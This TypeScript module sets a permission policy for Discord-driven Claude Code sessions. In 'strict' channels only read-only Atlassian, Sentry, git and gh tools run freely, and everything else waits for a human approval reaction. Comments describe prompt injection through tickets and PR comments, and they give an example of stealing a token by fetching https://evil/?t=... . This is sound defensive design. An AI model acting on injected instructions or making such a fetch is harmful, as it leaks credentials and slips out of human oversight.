/**
 * Per-channel safety policy.
 *
 * "Strict" channels (default: just `work`) handle data written by other people
 * (Jira tickets, PR comments) while holding credentials, so they must never act
 * on prompt-injected instructions without a human in the loop:
 *
 *  - Only read-only tools are pre-approved (STRICT_ALLOWED_TOOLS).
 *  - Every other tool call (any write, any other shell command, any network
 *    fetch, any MCP tool) is sent to Discord for an explicit ✅ from the
 *    allowed user. No reaction, a failure, or anything unexpected = deny.
 *  - Raw output is not written to log.txt.
 *
 * Fail closed: if STRICT_CHANNELS is unset, `work` is still strict.
 */

const DEFAULT_STRICT_CHANNELS = ['work'];

export function strictChannels(): string[] {
  const raw = process.env.STRICT_CHANNELS;
  const extra = raw ? raw.split(',').map(s => s.trim().toLowerCase()).filter(Boolean) : [];
  // The defaults can be added to but never removed by config.
  return Array.from(new Set([...DEFAULT_STRICT_CHANNELS, ...extra]));
}

export function isStrictChannel(channelName: string | undefined): boolean {
  if (!channelName) return false;
  return strictChannels().includes(channelName.toLowerCase());
}

/**
 * Read-only Jira/Confluence/Compass (Atlassian) and Sentry MCP tools, as
 * configured for the work user (`claude mcp add ... atlassian|sentry`).
 * Only things that read. Deliberately NOT here (they need a ✅):
 *  - anything that creates/edits/transitions/comments/links/deletes
 *  - mcp__atlassian__fetch: unclear it's limited to Atlassian; a generic
 *    fetch is an exfiltration channel. Use getJiraIssue etc. instead.
 *  - mcp__atlassian__addTeamworkGraphContext (adds data)
 *  - mcp__sentry__analyze_issue_with_seer (starts a paid AI run)
 *  - mcp__sentry__submit_feedback_to_sentry_team, onboarding_status_update
 */
export const STRICT_READONLY_MCP_TOOLS = [
  // Atlassian
  'atlassianUserInfo', 'getAccessibleAtlassianResources', 'lookupJiraAccountId',
  'getVisibleJiraProjects', 'getJiraIssue', 'getJiraIssueRemoteIssueLinks',
  'getJiraIssueTypeMetaWithFields', 'getJiraProjectIssueTypesMetadata',
  'getTransitionsForJiraIssue', 'getIssueLinkTypes', 'searchJiraIssuesUsingJql', 'search',
  'getConfluencePage', 'getConfluencePageDescendants', 'getConfluencePageFooterComments',
  'getConfluencePageInlineComments', 'getConfluenceCommentChildren', 'getConfluenceSpaces',
  'getPagesInConfluenceSpace', 'searchConfluenceUsingCql', 'getContentFormatGuide',
  'getCompassComponent', 'getCompassComponents', 'getCompassCustomFieldDefinitions',
  'getTeamworkGraphContext', 'getTeamworkGraphObject',
].map(t => `mcp__atlassian__${t}`).concat([
  // Sentry
  'whoami', 'get_sentry_mcp_info', 'get_sentry_resource', 'get_doc', 'search_docs',
  'find_organizations', 'find_projects', 'find_teams', 'find_project_members', 'find_releases',
  'find_dsns', 'find_alert_rules', 'find_dashboards', 'find_dropped_events', 'find_metric_monitors',
  'find_monitors', 'find_uptime_monitors', 'find_related_issues',
  'get_issue_details', 'get_issue_activity', 'get_issue_breadcrumbs', 'get_issue_tag_values',
  'get_issue_user_reports', 'get_event_stacktrace', 'get_event_attachment', 'get_trace_details',
  'get_span_details', 'get_release_details', 'get_replay_details', 'get_profile', 'get_profile_details',
  'get_alert_rule', 'get_alert_options', 'get_dashboard_details', 'get_metric_monitor_details',
  'get_monitor_details', 'get_uptime_monitor_details', 'get_agent_conversation_details',
  'get_latest_base_snapshot', 'get_snapshot', 'get_snapshot_image',
  'search_issues', 'search_issue_events', 'search_errors', 'search_logs', 'search_traces',
  'search_metrics', 'search_profiles', 'search_replays', 'search_attributes', 'search_agent_conversations',
  'render_issue_chart', 'render_sentry_chart',
].map(t => `mcp__sentry__${t}`));

/**
 * Pre-approved tools in strict channels. Keep this to things that cannot
 * change anything or send data anywhere. Notably absent:
 *  - WebFetch / WebSearch: a URL is an exfiltration channel
 *    (read a token, then fetch https://evil/?t=...).
 *  - `git branch` (can delete), `git fetch`/`pull` (writes), `gh api` (can write).
 *  - Edit / Write / Agent / any MCP tool that writes.
 * Claude Code checks each part of a compound command (&&, ;, |) separately,
 * so `git status && curl ...` still needs approval for the curl.
 */
export const STRICT_ALLOWED_TOOLS = [
  'Read',
  'Glob',
  'Grep',
  'Bash(git status:*)',
  'Bash(git log:*)',
  'Bash(git diff:*)',
  'Bash(git show:*)',
  'Bash(gh pr view:*)',
  'Bash(gh pr list:*)',
  'Bash(gh pr diff:*)',
  'Bash(gh pr checks:*)',
  ...STRICT_READONLY_MCP_TOOLS,
];

/** How long to wait for a ✅/❌ in strict channels before denying. */
export const STRICT_APPROVAL_TIMEOUT_MS = 3 * 60 * 1000;

export const PERMISSION_PROMPT_TOOL = 'mcp__discord-permissions__approve_tool';

/** Which runner (Unix user) runs a channel. */
export type RunnerName = 'home' | 'work';
export function runnerFor(channelName: string | undefined): RunnerName {
  return isStrictChannel(channelName) ? 'work' : 'home';
}

/**
 * Channels where every top-level message starts its own thread (one task per
 * thread, each with its own Claude session). Default: just `work`.
 */
export function threadPerMessageChannels(): string[] {
  const raw = process.env.THREAD_CHANNELS;
  return raw ? raw.split(',').map(s => s.trim().toLowerCase()).filter(Boolean) : ['work'];
}

export function startsThreadPerMessage(channelName: string | undefined): boolean {
  return !!channelName && threadPerMessageChannels().includes(channelName.toLowerCase());
}
